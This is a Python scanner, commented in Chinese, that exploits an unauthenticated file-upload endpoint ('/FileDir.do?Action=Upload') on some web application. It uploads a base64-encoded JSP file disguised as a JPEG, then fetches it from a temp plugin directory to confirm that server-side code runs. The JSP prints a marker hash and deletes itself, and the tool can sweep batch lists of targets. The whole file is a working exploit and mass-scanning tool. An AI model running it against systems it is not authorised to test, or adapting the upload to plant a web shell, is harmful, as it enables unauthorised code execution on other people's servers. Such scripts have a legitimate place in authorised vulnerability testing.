import requests
import argparse
import sys
import threading
import json
import base64
from urllib.parse import urljoin

# 禁用SSL警告
requests.packages.urllib3.disable_warnings()


def check_upload_vulnerability(url, timeout=10):
    """
    检测文件上传漏洞
    返回: (状态码, 是否存在漏洞, 文件名)
    """
    try:
        # 第一步：上传文件
        upload_url = urljoin(url, '/FileDir.do?Action=Upload')

        headers = {
            'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.524.126 Safari/537.36'
        }

        # 解码Base64文件内容
        file_content = base64.b64decode(
            "PCUKCm91dC5wcmludGxuKG5ldyBTdHJpbmcobmV3IHN1bi5taXNjLkJBU0U2NERlY29kZXIoKS5kZWNvZGVCdWZmZXIoIlpURTJOVFF5TVRFeE1HSmhNRE13T1RsaE1XTXdNemt6TXpjell6VmlORE09IikpKTsKCm5ldyBqYXZhLmlvLkZpbGUoYXBwbGljYXRpb24uZ2V0UmVhbFBhdGgocmVxdWVzdC5nZXRTZXJ2bGV0UGF0aCgpKSkuZGVsZXRlKCk7CgolPg==").decode(
            'utf-8')

        files = {
            'file': ('test.jsp', file_content, 'image/jpeg')
        }

        # 发送上传请求
        upload_response = requests.post(
            upload_url,
            headers=headers,
            files=files,
            timeout=timeout,
            verify=False,
            allow_redirects=False
        )

        # 检查上传是否成功
        if upload_response.status_code == 200 and 'FileName' in upload_response.text:
            try:
                # 解析返回的JSON获取文件名
                response_data = upload_response.json()
                file_name = response_data.get('Result', {}).get('FileName', '')

                if file_name:
                    # 第二步：访问上传的文件
                    access_url = urljoin(url, f'/Plugin/FileManage/Temp/{file_name}')

                    access_response = requests.get(
                        access_url,
                        timeout=timeout,
                        verify=False,
                        allow_redirects=False
                    )

                    # 检查文件是否可访问且包含特定内容
                    if (access_response.status_code == 200 and
                            'e165421110ba03099a1c0393373c5b43' in access_response.text):
                        return access_response.status_code, True, file_name

                    return access_response.status_code, False, file_name

            except json.JSONDecodeError:
                # 如果不是JSON响应，尝试其他方式解析
                if 'FileName' in upload_response.text:
                    # 简单提取文件名（假设格式为 "FileName":"xxx"）
                    import re
                    match = re.search(r'"FileName":"([^"]+)"', upload_response.text)
                    if match:
                        file_name = match.group(1)
                        return upload_response.status_code, True, file_name

        return upload_response.status_code, False, ""

    except requests.exceptions.RequestException:
        return 0, False, ""


def scan_target(target):
    """扫描单个目标"""
    try:
        if not target.startswith('http'):
            target = 'http://' + target

        status_code, is_vulnerable, file_name = check_upload_vulnerability(target)

        if status_code > 0:
            status = "存在漏洞" if is_vulnerable else "安全"
            file_info = f" -> 文件:{file_name}" if file_name else ""
            print(f"{target} -> 状态码:{status_code} -> {status}{file_info}")
        else:
            print(f"{target} -> 请求失败")

    except Exception as e:
        print(f"{target} -> 检测异常: {str(e)}")


def main():
    parser = argparse.ArgumentParser(description='文件上传漏洞检测工具')
    parser.add_argument('-u', '--url', help='单个目标URL')
    parser.add_argument('-f', '--file', help='批量检测文件')
    parser.add_argument('-t', '--timeout', type=int, default=10, help='请求超时时间')

    args = parser.parse_args()

    if not args.url and not args.file:
        print("使用方法: python upload_scanner.py -u URL 或 -f FILE")
        sys.exit(1)

    print("开始文件上传漏洞检测...")
    print("=" * 60)

    # 单个目标检测
    if args.url:
        scan_target(args.url)

    # 批量检测
    if args.file:
        try:
            with open(args.file, 'r', encoding='utf-8') as f:
                targets = [line.strip() for line in f if line.strip()]

            for target in targets:
                scan_target(target)

        except FileNotFoundError:
            print(f"文件不存在: {args.file}")

    print("=" * 60)
    print("检测完成")


if __name__ == '__main__':
    main()